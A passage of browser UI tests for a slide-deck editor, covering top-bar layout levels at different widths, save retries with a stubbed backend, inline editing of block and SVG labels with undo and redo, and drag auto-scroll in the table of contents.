        const gap = sameLine.length ? Math.min(...sameLine.map((r) => br.left - r.right)) : Infinity;
        if (!(gap >= 0 && gap <= 12)) {
          const fmt = (r) => [r.left, r.top, r.right, r.bottom].map((v) => Math.round(v)).join(",");
          throw new Error(`${name}: badge ${fmt(br)} is ${gap}px from the text end; text ${rects.map(fmt).join(" | ")}`);
        }
      }
    }
  }},
], { setup: _selectFirstModule });

// meridian-F7 (CR13): the top-bar density level is a function of the current
// width only. The level at a width must not depend on the widths before it.
uiSuite("meridian-CR13 top bar level has no history", [
  { name: "Level at each width equals the level after a fresh jump (sweep down, then up)", fn: async () => {
    const h = await _waitFor(() => _$("header[data-hdr-level]"), 2000);
    // Read the level from what is drawn (hidden labels sit at zero width), and
    // check that it agrees with the header's own data-hdr-level.
    const hiddenLabel = (sel) => _$$(sel, h).some((e) => e.style.width === "0px");
    const drawnLevel = () => {
      if (!hiddenLabel("[data-testid='view-switch'] [data-vs-label]")) return "4";
      if (!hiddenLabel("[data-hdr-label='3']")) return "3";
      if (!hiddenLabel("[data-hdr-label='2']")) return "2";
      return _$("[data-testid='present-btn']", h)?.parentElement?.style.flexShrink === "1" ? "0" : "1";
    };
    const settle = async (w) => {
      const lvl = await _hdrSettle(h, w);
      const drawn = drawnLevel();
      if (lvl !== drawn) throw new Error(`${w}px: data-hdr-level ${lvl} but drawn level ${drawn}`);
      return lvl;
    };
    const prev = h.style.width;
    const bad = [];
    try {
      // "Fresh" reference: a 64 px scan up from a narrow bar (the boot level is
      // low), then bisection to the exact edge of each level step. A level that
      // depends on history differs near a step: a width band next to the edge
      // gets one level from a narrower bar and another from a wider bar. Any
      // such band holds w - 1 or w (1 px), so check both directions there, and
      // at w - 8 and w + 8, against the fresh level.
      const fresh = new Map();
      await settle(700);
      for (const w of [1000, ...Array.from({ length: 15 }, (_, i) => 1024 + i * 64)]) fresh.set(w, await settle(w));
      const edges = await _hdrEdges(fresh, settle, bad);
      const freshAt = (x) => fresh.get(Math.max(...[...fresh.keys()].filter((k) => k <= x)));
      const pts = [...new Set(edges.flatMap((e) => [e.w - 8, e.w - 1, e.w, e.w + 8]))].filter((x) => x >= 1000 && x <= 1920).sort((a, b) => a - b);
      if (!edges.length) bad.push("no level edge found in 1000-1920px");
      await settle(2400);
      for (const w of [...pts].reverse()) { const got = await settle(w); if (got !== freshAt(w)) bad.push(`${w}px sweep down: ${got} vs fresh ${freshAt(w)}`); }
      await settle(700);
      for (const w of pts) { const got = await settle(w); if (got !== freshAt(w)) bad.push(`${w}px sweep up: ${got} vs fresh ${freshAt(w)}`); }
      // The reported case: a narrow bar that grows must get its labels back.
      await settle(1000);
      const grown = await settle(1440);
      if (grown !== freshAt(1440)) bad.push(`1000->1440: ${grown} vs fresh ${freshAt(1440)}`);
      // No flapping: the level stays put over many frames at a fixed width.
      for (const w of [1024, 1440, 1920]) {
        const first = await settle(w);
        for (let f = 0; f < 6; f++) { await _hdrFrames(); if (h.dataset.hdrLevel !== first) { bad.push(`${w}px flaps ${first}->${h.dataset.hdrLevel}`); break; } }
      }
      if (freshAt(1920) !== "4") bad.push(`1920px level ${freshAt(1920)}, want 4`);
    } finally {
      h.style.width = prev;
      await _hdrFrames();
    }
    if (bad.length) throw new Error(`${bad.length} mismatches — ${bad.slice(0, 4).join(" | ")}`);
  }},
], { setup: _selectFirstModule });

// meridian-F7 (CR01): the "file already holds this" signature moves only after
// a confirmed write. A failed or rejected save must be retried by the next
// identical flush, or the edit is lost.
uiSuite("meridian-CR01 local save retries after a failed write", [
  { name: "Failed save is retried; a confirmed save is not repeated", fn: async () => {
    const hooks = _hooks();
    if (!hooks.capturePostDemoFlushForTest || !hooks.flushDemoSaveForTest || !hooks.setGuidelinesForTest) throw new Error("save test hooks missing");
    const originalStorage = window.storage;
    const originalLocalSend = window.__velaSendDeckUpdate;
    const writes = [];
    let outcome = "fail";
    window.storage = { ...(originalStorage || {}), set: async () => {}, delete: async () => {} };
    window.__velaSendDeckUpdate = (payload) => {
      writes.push(payload);
      if (outcome === "reject") return Promise.reject(new Error("save failed (test)"));
      return Promise.resolve(outcome === "ok");
    };
    const flush = () => hooks.flushDemoSaveForTest(hooks.capturePostDemoFlushForTest(), { local: true, storage: false });
    try {
      hooks.setGuidelinesForTest("meridian-F7 unsaved edit");
      await _wait(50);
      flush();
      await _waitFor(() => writes.length === 1, 2000);
      await _wait(30);
      flush(); // same payload, previous write failed: must write again
      await _waitFor(() => writes.length === 2, 2000).catch(() => { throw new Error("identical flush after a failed save was skipped"); });
      outcome = "reject";
      await _wait(30);
      flush();
      await _waitFor(() => writes.length === 3, 2000).catch(() => { throw new Error("identical flush after a failed save was skipped (2)"); });
      await _wait(30);
      flush(); // previous write rejected: must write again
      await _waitFor(() => writes.length === 4, 2000).catch(() => { throw new Error("identical flush after a rejected save was skipped"); });
      outcome = "ok";
      await _wait(30);
      flush();
      await _waitFor(() => writes.length === 5, 2000).catch(() => { throw new Error("retry after failures was skipped"); });
      await _wait(30);
      flush(); // confirmed on disk now: nothing to write
      await _wait(200);
      if (writes.length !== 5) throw new Error(`confirmed payload written again (${writes.length} writes)`);
      if (writes.some((p) => p.guidelines !== "meridian-F7 unsaved edit")) throw new Error("wrong payload sent");
    } finally {
      window.storage = originalStorage;
      window.__velaSendDeckUpdate = originalLocalSend;
      hooks.restoreStartupDeck?.();
      await _wait(100);
    }
  }},
]);

// meridian-F8 (CR01): with a slow backend, the file must end equal to the
// latest deck state after all writes settle — also when the latest state is
// the one the file held before the in-flight write (edit, then undo).
const _meridianF8SlowSave = async (steps, want) => {
  const hooks = _hooks();
  if (!hooks.capturePostDemoFlushForTest || !hooks.flushDemoSaveForTest || !hooks.setGuidelinesForTest) throw new Error("save test hooks missing");
  const originalStorage = window.storage;
  const originalLocalSend = window.__velaSendDeckUpdate;
  const calls = [];
  let pending = 0;
  let disk = null;
  let latency = 0;
  window.storage = { ...(originalStorage || {}), set: async () => {}, delete: async () => {} };
  // Stub backend: each write lands on "disk" in call order after `latency` ms.
  window.__velaSendDeckUpdate = (payload) => {
    calls.push(payload.guidelines);
    pending++;
    return new Promise((r) => setTimeout(() => { disk = payload.guidelines; pending--; r(true); }, latency));
  };
  const flush = () => hooks.flushDemoSaveForTest(hooks.capturePostDemoFlushForTest(), { local: true, storage: false });
  const edit = async (g) => {
    hooks.setGuidelinesForTest(g);
    await _wait(50);
    flush();
    await _wait(30);
  };
  try {
    // Baseline: a confirmed write puts "base" on disk.
    await edit("meridian-F8 base");
    await _waitFor(() => pending === 0 && disk === "meridian-F8 base", 2000);
    latency = 400;
    for (const g of steps) await edit(g); // later steps run while the first write is in flight
    await _waitFor(() => pending === 0, 3000);
    await _wait(100);
    if (disk !== want) throw new Error(`disk "${disk}", want "${want}"; calls ${JSON.stringify(calls)}`);
    // Settled and equal: one more flush of the same state writes nothing.
    const n = calls.length;
    flush();
    await _wait(200);
    if (calls.length !== n) throw new Error(`settled state written again; calls ${JSON.stringify(calls)}`);
  } finally {
    window.storage = originalStorage;
    window.__velaSendDeckUpdate = originalLocalSend;
    hooks.restoreStartupDeck?.();
    await _wait(100);
  }
};
uiSuite("meridian-CR01 local save ends at the latest state with a slow backend", [
  { name: "Edit, then undo during the in-flight write: file ends at the original", fn: () => _meridianF8SlowSave(["meridian-F8 edit", "meridian-F8 base"], "meridian-F8 base") },
  { name: "Edit, then edit again during the in-flight write: file ends at the last edit", fn: () => _meridianF8SlowSave(["meridian-F8 edit", "meridian-F8 edit 2"], "meridian-F8 edit 2") },
]);

// tideline-CR26: every rendered block text is inline-editable in the editor.
// Find the click-to-edit display node for an exact text inside the slide.
const _tlEditNode = (text) => _$$("div", _mrdViewport() || document).find((el) =>
  el.style.cursor === "pointer" && el.textContent.trim() === text && !_$$("div", el).some((c) => c.style.cursor === "pointer"));
// Click the text, type the new value, commit with Enter, wait for the new text.
const _tlEdit = async (from, to, shown = to) => {
  const node = await _waitFor(() => _tlEditNode(from), 2000).catch(() => { throw new Error(`"${from}" is not inline-editable`); });
  _click(node);
  const ed = await _waitFor(() => _$("[contenteditable='true']", _mrdViewport()), 1500);
  ed.textContent = to;
  ed.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
  await _waitFor(() => !_$("[contenteditable='true']") && _tlEditNode(shown), 2000).catch(() => { throw new Error(`"${from}" -> "${to}" did not commit`); });
};
uiSuite("tideline-CR26 edit every block text", [
  { name: "CR26: checklist item text and status label edit inline, with undo and redo", fn: async () => {
    const hooks = _hooks();
    await _mrdInject([{ type: "checklist", items: [{ text: "Task one", status: "pending" }, { text: "Task two", status: "done" }] }], null,
      (vp) => vp?.textContent.includes("Task one") ? vp : null);
    const past0 = hooks.getHistoryCounts ? hooks.getHistoryCounts().past : 0;
    try {
      await _tlEdit("Task one", "Task edited");
      await _tlEdit("PENDING", "blocked", "BLOCKED");
      const blockedCol = _tlEditNode("BLOCKED")?.style.color;
      if (!/239, 68, 68|#ef4444/i.test(blockedCol || "")) throw new Error(`typed status did not switch the status (color ${blockedCol})`);
      await _tlEdit("DONE", "Shipped");
      _key("z", { ctrlKey: true });
      await _waitFor(() => _tlEditNode("DONE"), 2000).catch(() => { throw new Error("undo did not restore the label"); });
      _key("y", { ctrlKey: true });
      await _waitFor(() => _tlEditNode("Shipped"), 2000).catch(() => { throw new Error("redo did not restore the custom label"); });
      await _tlEdit("Shipped", "", "DONE");
    } finally {
      await _mrdUndoTo(past0);
    }
  }},
  { name: "CR26: comparison, matrix, number-row, progress and flow texts edit inline", fn: async () => {
    const cases = [
      [[{ type: "comparison", dividerLabel: "OR", items: [{ title: "Left col", items: ["Left point"] }, { title: "Right col", items: [{ text: "Right point" }] }] }],
        [["Left col", "Left new"], ["Right col", "Right new"], ["Left point", "LP new"], ["Right point", "RP new"], ["OR", "VERSUS"]]],
      [[{ type: "matrix", xLeft: "Low X", xRight: "High X", yTop: "High Y", yBottom: "Low Y", quadrants: [{ title: "Q one", items: ["Q point"] }, { title: "Q two" }, { title: "Q three" }, { title: "Q four" }] }],
        [["Q one", "Q1 new"], ["Q point", "QP new"], ["Low X", "LX new"], ["High Y", "HY new"]]],
      [[{ type: "number-row", items: [{ value: "42", label: "Answers" }, { value: "7", label: "Days" }] }],
        [["42", "43"], ["Answers", "Replies"]]],
      [[{ type: "progress", leftLabel: "Start", rightLabel: "End", annotation: "Note here", items: [{ label: "Bar", value: 40 }] }],
        [["Start", "Begin"], ["End", "Finish"], ["Note here", "Note new"]]],
      [[{ type: "flow", gateLabel: "Gate", items: [{ label: "A", gate: true }, { label: "B" }] }],
        [["Gate", "Check"]]],
    ];
    for (const [blocks, edits] of cases) {
      await _mrdInject(blocks, null, (vp) => vp?.textContent.includes(edits[0][0]) ? vp : null);
      // Undo one step per edit (history counts stop growing at MAX_HISTORY).
      let done = 0;
      try {
        for (const [from, to] of edits) { await _tlEdit(from, to); done++; }
      } catch (e) { throw new Error(`${blocks[0].type}: ${e.message}`); }
      finally { document.activeElement?.blur?.(); for (let k = 0; k < done; k++) { _key("z", { ctrlKey: true }); await _wait(60); } }
      await _waitFor(() => _tlEditNode(edits[0][0]), 2000).catch(() => { throw new Error(`${blocks[0].type}: undo did not restore the text`); });
    }
  }},
  { name: "CR26: a cleared text keeps a clickable target and can be typed again", fn: async () => {
    const cases = [
      [{ type: "checklist", items: [{ text: "Task one", status: "pending" }] }, "Task one"],
      [{ type: "comparison", items: [{ title: "L", items: ["Left point"] }, { title: "R", items: ["Right point"] }] }, "Left point"],
      [{ type: "matrix", quadrants: [{ title: "Q1", items: ["Q point"] }, { title: "Q2" }, { title: "Q3" }, { title: "Q4" }] }, "Q point"],
      [{ type: "number-row", items: [{ value: "42", label: "Answers" }] }, "42"],
      [{ type: "bullets", items: ["Bullet one", "Bullet two"] }, "Bullet one"],
    ];
    for (const [block, from] of cases) {
      await _mrdInject([block], null, (vp) => vp?.textContent.includes(from) ? vp : null);
      let done = 0;
      try {
        await _tlEdit(from, "", EDIT_PLACEHOLDER); done++;
        const node = _tlEditNode(EDIT_PLACEHOLDER);
        const r = node.getBoundingClientRect();
        if (!(r.width > 4 && r.height > 4)) throw new Error(`empty target is ${r.width}x${r.height}`);
        // With the pointer on it, the item's hover toolbar must not cover the placeholder.
        const ph = _$("[data-vela-placeholder]", node);
        ph.dispatchEvent(new MouseEvent("mouseover", { bubbles: true }));
        await _wait(80);
        const pr = ph.getBoundingClientRect();
        const hit = document.elementFromPoint(pr.left + pr.width / 2, pr.top + pr.height / 2);
        if (!node.contains(hit)) throw new Error(`placeholder is covered by ${hit?.tagName} "${(hit?.textContent || "").slice(0, 20)}"`);
        await _tlEdit(EDIT_PLACEHOLDER, "Typed again"); done++;
      } catch (e) { throw new Error(`${block.type}: ${e.message}`); }
      finally { document.activeElement?.blur?.(); for (let k = 0; k < done; k++) { _key("z", { ctrlKey: true }); await _wait(60); } }
      await _waitFor(() => _tlEditNode(from), 2000).catch(() => { throw new Error(`${block.type}: undo did not restore the text`); });
    }
  }},
  { name: "CR26: SVG labels (cycle, funnel, flow loop) edit inline, with undo and redo, and do not zoom", fn: async () => {
    const svgText = (t) => _$$("text[data-svg-edit]", _mrdViewport() || document).find((el) => el.textContent.trim() === t);
    const zoomed = () => document.body.textContent.includes("ESC or click to close");
    const svgEdit = async (from, to, key = "Enter") => {
      const node = await _waitFor(() => svgText(from), 2000).catch(() => { throw new Error(`"${from}" is not an editable SVG label`); });
      _clickMod(node);
      const inp = await _waitFor(() => _$("[data-testid='svg-text-edit']", _mrdViewport()), 1500).catch(() => { throw new Error(`"${from}": no edit input`); });
      if (zoomed()) throw new Error(`"${from}": click opened the zoom overlay`);
      if (document.activeElement !== inp) throw new Error(`"${from}": input has no focus`);
      inp.value = to;
      inp.dispatchEvent(new KeyboardEvent("keydown", { key, bubbles: true, cancelable: true }));
      const shown = key === "Escape" ? from : to;
      await _waitFor(() => !_$("[data-testid='svg-text-edit']") && svgText(shown), 2000).catch(() => { throw new Error(`"${from}" -> "${to}" (${key}) did not show "${shown}"`); });
    };
    const cases = [
      [{ type: "cycle", centerLabel: "Center L", centerSub: "Center S", items: [{ label: "CyA" }, { label: "CyB" }, { label: "CyC" }] }, [["CyA", "CyA2"], ["Center L", "CL2"], ["Center S", "CS2"]]],
      [{ type: "funnel", items: [{ label: "FunA", value: "100", drop: "-40%" }, { label: "FunB", value: "60" }] }, [["FunA", "FunA2"], ["100", "101"], ["-40%", "-41%"]]],
      [{ type: "flow", loop: true, loopLabel: "LoopH", items: [{ label: "A" }, { label: "B" }] }, [["LoopH", "LoopH2"]]],
      [{ type: "flow", loop: true, direction: "vertical", loopLabel: "LoopV", items: [{ label: "A" }, { label: "B" }] }, [["LoopV", "LoopV2"]]],
    ];
    for (const [block, edits] of cases) {
      await _mrdInject([block], null, (vp) => vp && svgText(edits[0][0]) ? vp : null);
      let done = 0;
      try {
        await svgEdit(edits[0][0], "Cancelled", "Escape");
        for (const [from, to] of edits) {
          await svgEdit(from, to); done++;
          _key("z", { ctrlKey: true });
          await _waitFor(() => svgText(from), 2000).catch(() => { throw new Error(`undo did not restore "${from}"`); });
          _key("y", { ctrlKey: true });
          await _waitFor(() => svgText(to), 2000).catch(() => { throw new Error(`redo did not restore "${to}"`); });
        }
      } catch (e) { throw new Error(`${block.type}: ${e.message}`); }
      finally { document.activeElement?.blur?.(); for (let k = 0; k < done; k++) { _key("z", { ctrlKey: true }); await _wait(60); } }
      await _waitFor(() => svgText(edits[0][0]), 2000).catch(() => { throw new Error(`${block.type}: undo did not restore the text`); });
    }
  }},
  { name: "CR26: a cleared optional SVG label shows a placeholder and can be typed again", fn: async () => {
    const texts = () => _$$("text[data-svg-edit]", _mrdViewport() || document);
    const svgText = (t) => texts().find((el) => el.textContent.trim() === t);
    const open = async (node, what) => {
      _clickMod(node);
      return _waitFor(() => _$("[data-testid='svg-text-edit']", _mrdViewport()), 1500).catch(() => { throw new Error(`${what}: no edit input`); });
    };
    const commit = (inp, v) => { inp.value = v; inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true })); };
    const cases = [
      [{ type: "cycle", centerLabel: "CtrL", centerSub: "CtrS", items: [{ label: "CyA" }, { label: "CyB" }] }, ["CtrL", "CtrS"]],
      [{ type: "funnel", items: [{ label: "FunA", value: "100", drop: "-40%" }] }, ["100", "-40%"]],
      [{ type: "flow", loop: true, loopLabel: "LoopH", items: [{ label: "A" }, { label: "B" }] }, ["LoopH"]],
      [{ type: "flow", loop: true, direction: "vertical", loopLabel: "LoopV", items: [{ label: "A" }, { label: "B" }] }, ["LoopV"]],
    ];
    for (const [block, labels] of cases) {
      await _mrdInject([block], null, (vp) => vp && svgText(labels[0]) ? vp : null);
      for (const from of labels) {
        let done = 0;
        try {
          const before = new Set(texts().filter((el) => el.textContent.trim() === EDIT_PLACEHOLDER));
          commit(await open(svgText(from), from), ""); done++;
          const ph = await _waitFor(() => !_$("[data-testid='svg-text-edit']") && texts().find((el) => el.textContent.trim() === EDIT_PLACEHOLDER && !before.has(el)), 2000)
            .catch(() => { throw new Error(`"${from}": cleared label shows no placeholder`); });
          if (!_$("[data-vela-placeholder]", ph)) throw new Error(`"${from}": placeholder is not marked`);
          const r = ph.getBoundingClientRect();
          if (!(r.width > 4 && r.height > 4)) throw new Error(`"${from}": placeholder target is ${r.width}x${r.height}`);
          commit(await open(ph, `"${from}" placeholder`), "Back " + from); done++;
          await _waitFor(() => !_$("[data-testid='svg-text-edit']") && svgText("Back " + from), 2000).catch(() => { throw new Error(`"${from}": re-typed text not shown`); });
        } catch (e) { throw new Error(`${block.type}: ${e.message}`); }
        finally { document.activeElement?.blur?.(); for (let k = 0; k < done; k++) { _key("z", { ctrlKey: true }); await _wait(60); } }
        await _waitFor(() => svgText(from), 2000).catch(() => { throw new Error(`${block.type}: undo did not restore "${from}"`); });
      }
    }
  }},
  { name: "CR26: empty optional SVG labels show no placeholder in Present mode", fn: async () => {
    await _mrdInject([{ type: "cycle", items: [{ label: "PcA" }, { label: "PcB" }] }, { type: "funnel", items: [{ label: "PfA" }] }], null,
      (vp) => vp && _$$("text[data-svg-edit]", vp).some((el) => el.textContent.trim() === "PcA") ? vp : null);
    const n = _$$("[data-vela-placeholder]", _mrdViewport()).length;
    if (n < 4) throw new Error(`editor shows ${n} placeholders, want >= 4 (center label, sub, value, drop)`);
    document.activeElement?.blur(); await _wait(100);
    _key("f");
    try {
      await _waitFor(() => !_$("header") && document.body.textContent.includes("PcA"), 2000);
      await _wait(150);
      const ph = _$$("[data-vela-placeholder]").length, ed = _$$("[data-svg-edit]").length;
      if (ph || ed) throw new Error(`Present mode shows ${ph} placeholders and ${ed} editable SVG labels`);
    } finally {
      _key("f");
      await _waitFor(() => _$("header"), 2000);
    }
  }},
  { name: "CR26: opening an SVG label input does not move or cover the other labels", fn: async () => {
    await _mrdInject([{ type: "funnel", items: [{ label: "LsA", value: "10K", drop: "-40%" }, { label: "LsB", value: "4K" }, { label: "LsC", value: "1K" }] }], null,
      (vp) => vp && _$$("text[data-svg-edit]", vp).some((el) => el.textContent.trim() === "LsA") ? vp : null);
    await _wait(1000); // let the entrance (stagger) animation settle before measuring
    const texts = () => _$$("text[data-svg-edit]", _mrdViewport());
    const others = () => texts().filter((el) => el.textContent.trim() !== "LsA");
    const r0 = others().map((el) => el.getBoundingClientRect());
    _clickMod(texts().find((el) => el.textContent.trim() === "LsA"));
    const inp = await _waitFor(() => _$("[data-testid='svg-text-edit']", _mrdViewport()), 1500);
    try {
      await _mrdFrame();
      const r1 = others().map((el) => el.getBoundingClientRect());
      r0.forEach((a, i) => {
        const b = r1[i];
        if (Math.abs(a.left - b.left) > 1 || Math.abs(a.top - b.top) > 1) throw new Error(`label ${i} moved ${b.left - a.left},${b.top - a.top}px`);
      });
      const ir = inp.getBoundingClientRect();
      const cover = r1.find((b) => ir.left < b.right - 1 && ir.right > b.left + 1 && ir.top < b.bottom - 1 && ir.bottom > b.top + 1);
      if (cover) throw new Error("input covers an adjacent label");
    } finally {
      inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true, cancelable: true }));
      await _waitFor(() => !_$("[data-testid='svg-text-edit']"), 1500);
    }
  }},
  { name: "CR26: typed status names ignore case, underscore and hyphen", fn: async () => {
    const hooks = _hooks();
    await _mrdInject([{ type: "checklist", items: [{ text: "St one", status: "pending" }, { text: "St two", status: "done" }] }], null,
      (vp) => vp?.textContent.includes("St one") ? vp : null);
    const past0 = hooks.getHistoryCounts ? hooks.getHistoryCounts().past : 0;
    try {
      await _tlEdit("PENDING", "in_progress", "IN PROGRESS");
      await _tlEdit("DONE", "In-Progress", "IN PROGRESS");
      // A save that normalizes to the current state shows the default label at once.
      await _tlEdit("IN PROGRESS", "in_progress", "IN PROGRESS");
      await _tlEdit("IN PROGRESS", "", "IN PROGRESS");
      const cols = _$$("div", _mrdViewport()).filter((el) => el.style.cursor === "pointer" && el.textContent.trim() === "IN PROGRESS").map((el) => el.style.color);
      if (cols.length !== 2 || !cols.every((c) => /245, 158, 11|#f59e0b/i.test(c))) throw new Error(`status not switched to in-progress (${cols})`);
    } finally {
      await _mrdUndoTo(past0);
    }
  }},
  { name: "CR26: empty-text placeholder is invisible until its block is hovered, and keeps its size", fn: async () => {
    await _mrdInject([{ type: "funnel", items: [{ label: "PhA", value: "10K" }, { label: "PhB", value: "4K" }] }], null,
      (vp) => vp && _$$("text[data-svg-edit]", vp).some((el) => el.textContent.trim() === "PhA") ? vp : null);
    await _wait(1000);
    document.activeElement?.blur(); await _wait(100);
    const vp = _mrdViewport();
    const ph = _$("[data-vela-placeholder]", vp);
    if (!ph) throw new Error("no placeholder found");
    const host = ph.closest("[data-block-type]");
    const op = () => parseFloat(getComputedStyle(ph).opacity);
    await _mrdUnhover(host);
    const r0 = ph.getBoundingClientRect();
    if (op() !== 0) throw new Error(`placeholder opacity ${op()} without hover, want 0`);
    await _mrdHover(host);
    if (!(op() > 0.2)) throw new Error(`placeholder opacity ${op()} on hover, want visible`);
    const r1 = ph.getBoundingClientRect();
    if (Math.abs(r0.width - r1.width) > 0.5 || Math.abs(r0.height - r1.height) > 0.5 || Math.abs(r0.left - r1.left) > 0.5) throw new Error("placeholder box changed on hover");
    if (!(r0.width > 4 && r0.height > 4)) throw new Error(`hidden placeholder target is ${r0.width}x${r0.height}`);
    await _mrdUnhover(host);
    if (op() !== 0) throw new Error("placeholder stays visible after hover ends");
  }},
  { name: "CR26: markup typed into an SVG label is stored like the same input in an HTML text", fn: async () => {
    const typed = "<b>hi</b> sub";
    // HTML path: the value EditableText stores for this input, as shown.
    await _mrdInject([{ type: "checklist", items: [{ text: "Task one", status: "pending" }] }], null,
      (vp) => vp?.textContent.includes("Task one") ? vp : null);
    let done = 0, want;
    try {
      _click(await _waitFor(() => _tlEditNode("Task one"), 2000));
      const ed = await _waitFor(() => _$("[contenteditable='true']", _mrdViewport()), 1500);
      ed.textContent = typed;
      ed.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      await _waitFor(() => !_$("[contenteditable='true']"), 2000); done++;
      want = _$$("div", _mrdViewport()).filter((el) => el.style.cursor === "pointer" && el.textContent.trim() !== "PENDING" && !_$$("div", el).some((c) => c.style.cursor === "pointer"))[0]?.textContent.trim();
    } finally { document.activeElement?.blur?.(); for (let k = 0; k < done; k++) { _key("z", { ctrlKey: true }); await _wait(60); } }
    if (!want || /[<>]/.test(want)) throw new Error(`HTML text kept markup: "${want}"`);
    // SVG path: funnel value, cycle centre label, flow loop label.
    const svgText = (t) => _$$("text[data-svg-edit]", _mrdViewport() || document).find((el) => el.textContent.trim() === t);
    const cases = [
      [{ type: "funnel", items: [{ label: "FunA", value: "100" }] }, "100"],
      [{ type: "cycle", centerLabel: "CtrL", items: [{ label: "CyA" }, { label: "CyB" }] }, "CtrL"],
      [{ type: "flow", loop: true, loopLabel: "LoopH", items: [{ label: "A" }, { label: "B" }] }, "LoopH"],
    ];
    for (const [block, from] of cases) {
      await _mrdInject([block], null, (vp) => vp && svgText(from) ? vp : null);
      let n = 0;
      try {
        _clickMod(svgText(from));
        const inp = await _waitFor(() => _$("[data-testid='svg-text-edit']", _mrdViewport()), 1500);
        inp.value = typed;
        inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
        await _waitFor(() => !_$("[data-testid='svg-text-edit']") && svgText(want), 2000).catch(() => {
          throw new Error(`typed markup shows "${_$$("text[data-svg-edit]", _mrdViewport()).map((el) => el.textContent).join("|")}", want "${want}"`);
        }); n++;
      } catch (e) { throw new Error(`${block.type}: ${e.message}`); }
      finally { document.activeElement?.blur?.(); for (let k = 0; k < n; k++) { _key("z", { ctrlKey: true }); await _wait(60); } }
    }
  }},
  { name: "CR26: an empty flow loop label placeholder sits where the filled label sits", fn: async () => {
    const texts = () => _$$("text[data-svg-edit]", _mrdViewport() || document);
    const svgText = (t) => texts().find((el) => el.textContent.trim() === t);
    const cx = (el) => { const r = el.getBoundingClientRect(); return (r.left + r.right) / 2; };
    const cy = (el) => { const r = el.getBoundingClientRect(); return (r.top + r.bottom) / 2; };
    for (const [dir, lab] of [["horizontal", "LoopP"], ["vertical", "LoopQ"]]) {
      await _mrdInject([{ type: "flow", loop: true, direction: dir, loopLabel: lab, items: [{ label: "A" }, { label: "B" }, { label: "C" }] }], null,
        (vp) => vp && svgText(lab) ? vp : null);
      await _wait(900); // let the entrance animation settle before measuring
      let done = 0;
      try {
        const f = svgText(lab), fx = cx(f), fy = cy(f);
        _clickMod(f);
        const inp = await _waitFor(() => _$("[data-testid='svg-text-edit']", _mrdViewport()), 1500);
        inp.value = "";
        inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true })); done++;
        const ph = await _waitFor(() => !_$("[data-testid='svg-text-edit']") && texts().find((el) => el.textContent.trim() === EDIT_PLACEHOLDER), 2000);
        await _wait(200);
        const px = cx(ph), py = cy(ph);
        if (Math.abs(px - fx) > 4 || Math.abs(py - fy) > 4) throw new Error(`placeholder at ${px.toFixed(1)},${py.toFixed(1)}, label at ${fx.toFixed(1)},${fy.toFixed(1)}`);
      } catch (e) { throw new Error(`${dir}: ${e.message}`); }
      finally { document.activeElement?.blur?.(); for (let k = 0; k < done; k++) { _key("z", { ctrlKey: true }); await _wait(60); } }
    }
  }},
], { setup: _selectFirstModule });

// CR21: while a slide or section is dragged in the TOC, the pointer near the top /
// bottom edge of the scroll pane scrolls it, so a drop can reach the first / last
// section. The pane is made short here so it overflows with any deck.
async function _tidelineTocDrag(fn) {
  const tree = await _waitFor(() => document.querySelector('[data-testid="toc-tree"]'), 3000);
  // The pane is the list panel that scrolls. Since v13.81 the tree sits in an
  // EditorSearch wrapper, so it is not always the direct parent of the tree.
  let pane = tree.parentElement;
  while (pane && !/(auto|scroll)/.test(getComputedStyle(pane).overflowY)) pane = pane.parentElement;
  if (!pane) throw new Error("no TOC scroll pane");
  const old = pane.style.maxHeight;
  pane.style.maxHeight = Math.max(90, Math.min(220, Math.floor(tree.offsetHeight / 2))) + "px";
  try {
    await _wait(60);
    const sc = tocScrollParent(tree);
    if (sc !== pane) throw new Error("TOC pane does not overflow");
    return await fn(sc, tree);
  } finally { pane.style.maxHeight = old; }
}
function _tidelineFire(dt) { return (el, type, extra) => el.dispatchEvent(new DragEvent(type, Object.assign({ bubbles: true, cancelable: true, dataTransfer: dt }, extra))); }
// Fire dragover at (x, y) every 40ms until cond() or timeout; return cond().
async function _tidelineHold(el, fire, x, y, cond, ms) {
  const t0 = performance.now();
  while (performance.now() - t0 < ms) { fire(el, "dragover", { clientX: x, clientY: y }); await _wait(40); if (cond()) return true; }
  return cond();
}
const _tidelineRows = () => _$$('[data-testid="toc-slide-row"]');
// The title span has flex:1 (the number / time spans before it change on a move).
const _tidelineTitle = (r) => { const t = _$$("span", r).find((x) => x.style.flex && x.style.flex.startsWith("1")); return ((t || r).textContent || "").trim(); };

uiSuite("tideline-CR21 TOC drag auto-scroll", [
  { name: "Speed is 0 in the middle, grows toward each edge, and is 0 far outside", fn: async () => {
    const v = (y) => tocAutoScrollSpeed(y, 100, 500);
    if (v(300) !== 0) throw new Error("middle scrolls: " + v(300));
    if (!(v(150) < 0 && v(110) < v(150) && v(101) <= v(110))) throw new Error("top zone speed: " + [v(150), v(110), v(101)]);
    if (!(v(450) > 0 && v(490) > v(450) && v(499) >= v(490))) throw new Error("bottom zone speed: " + [v(450), v(490), v(499)]);
    if (v(90) !== -TOC_AUTOSCROLL_MAX || v(510) !== TOC_AUTOSCROLL_MAX) throw new Error("just outside is not full speed");
    if (v(0) !== 0 || v(700) !== 0 || tocAutoScrollSpeed(NaN, 0, 10) !== 0 || tocAutoScrollSpeed(5, 10, 10) !== 0) throw new Error("far outside / bad input scrolls");
  }},
  { name: "Drag near the top scrolls up to the start; drop lands in the first section", fn: () => _tidelineTocDrag(async (sc) => {
    sc.scrollTop = sc.scrollHeight; await _wait(60);
    const before = _tidelineRows().map(_tidelineTitle);
    if (before.length < 3) throw new Error("need >=3 slide rows");
    const src = _tidelineRows()[before.length - 1];
    const r = sc.getBoundingClientRect(); const x = r.left + r.width / 2;
    const fire = _tidelineFire(new DataTransfer());
    fire(src, "dragstart");
    try {
      if (!(await _tidelineHold(sc, fire, x, r.top + 3, () => sc.scrollTop === 0, 6000))) throw new Error("did not reach the top: " + sc.scrollTop);
      const dst = _tidelineRows()[0]; const b = dst.getBoundingClientRect();
      if (b.bottom < r.top || b.top > r.bottom) throw new Error("first row not visible after scroll");
      fire(dst, "dragover", { clientX: b.left + 5, clientY: b.top + 2 });
